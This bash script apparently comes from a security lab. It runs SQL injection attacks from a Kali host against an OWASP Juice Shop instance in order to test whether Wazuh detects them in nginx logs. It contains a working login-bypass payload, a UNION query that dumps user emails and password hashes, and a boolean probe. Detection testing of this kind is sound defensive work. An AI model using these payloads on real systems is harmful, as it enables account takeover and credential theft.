#!/bin/bash
# Phase 4 web attack: SQL injection against OWASP Juice Shop on WEB01 (DMZ), from KALI01.
#   T1190 Exploit Public-Facing Application;  SQLi (T1505-adjacent reconnaissance of data)
# WEB01 serves Juice Shop behind nginx on http://10.10.20.10 (the container listens on
# 127.0.0.1:3000 only). nginx access.log is the Wazuh source for web rules (31103/31164).
# Two payloads, deliberately chosen to show a detection asymmetry:
#   1. Login bypass  -> POST /rest/user/login, payload in the JSON *body* (not in access.log URL).
#   2. UNION on search -> GET /rest/products/search?q=..., payload in the *URL* (is in access.log).
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/13-web01-juiceshop.sh
set -u
T=http://10.10.20.10
echo "== start $(date -u +%FT%TZ)"

echo "== baseline: site reachable"
curl -s -o /dev/null -w "GET / -> %{http_code}\n" -m 8 "$T/"

echo "== 1. SQLi authentication bypass (login as the first user, no password)"
# email = ' OR 1=1--  logs in as admin@juice-sh.op (first row). Payload is in the POST body.
resp=$(curl -s -m 10 -X POST "$T/rest/user/login" \
    -H 'Content-Type: application/json' \
    --data '{"email":"'"'"' OR 1=1--","password":"x"}')
if echo "$resp" | grep -q '"token"'; then
    echo "   login bypass SUCCEEDED (got an auth token)"
    echo "$resp" | sed -E 's/("token":")[^"]{16}[^"]*/\1<token>/' | cut -c1-200
else
    echo "   login bypass response: $(echo "$resp" | cut -c1-160)"
fi

echo "== 2. UNION-based SQLi on product search (dump Users table)"
# Juice Shop product search is injectable; the product SELECT has 10 columns (confirmed by the
# "same number of result columns" error at other counts). email -> name field, password -> description.
Q="qwert'))UNION SELECT id,email,password,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM Users--"
code=$(curl -s -o /tmp/js-union.json -w "%{http_code}" -m 12 -G "$T/rest/products/search" --data-urlencode "q=$Q")
echo "   GET /rest/products/search?q=<UNION ... FROM Users--> -> $code"
if grep -q '@' /tmp/js-union.json 2>/dev/null; then
    n=$(grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]+' /tmp/js-union.json | sort -u | wc -l)
    echo "   extracted $n distinct email/hash pair(s) from the response (credentials dumped)"
    grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]+' /tmp/js-union.json | sort -u | head -5 | sed 's/^/     /'
else
    echo "   response head: $(cut -c1-160 /tmp/js-union.json 2>/dev/null)"
fi

echo "== 3. classic error/boolean probe in the URL (sure to be logged)"
curl -s -o /dev/null -w "   q=' OR '1'='1 -> %{http_code}\n" -m 8 -G "$T/rest/products/search" --data-urlencode "q=' OR '1'='1"

rm -f /tmp/js-union.json
echo "== done $(date -u +%FT%TZ)"
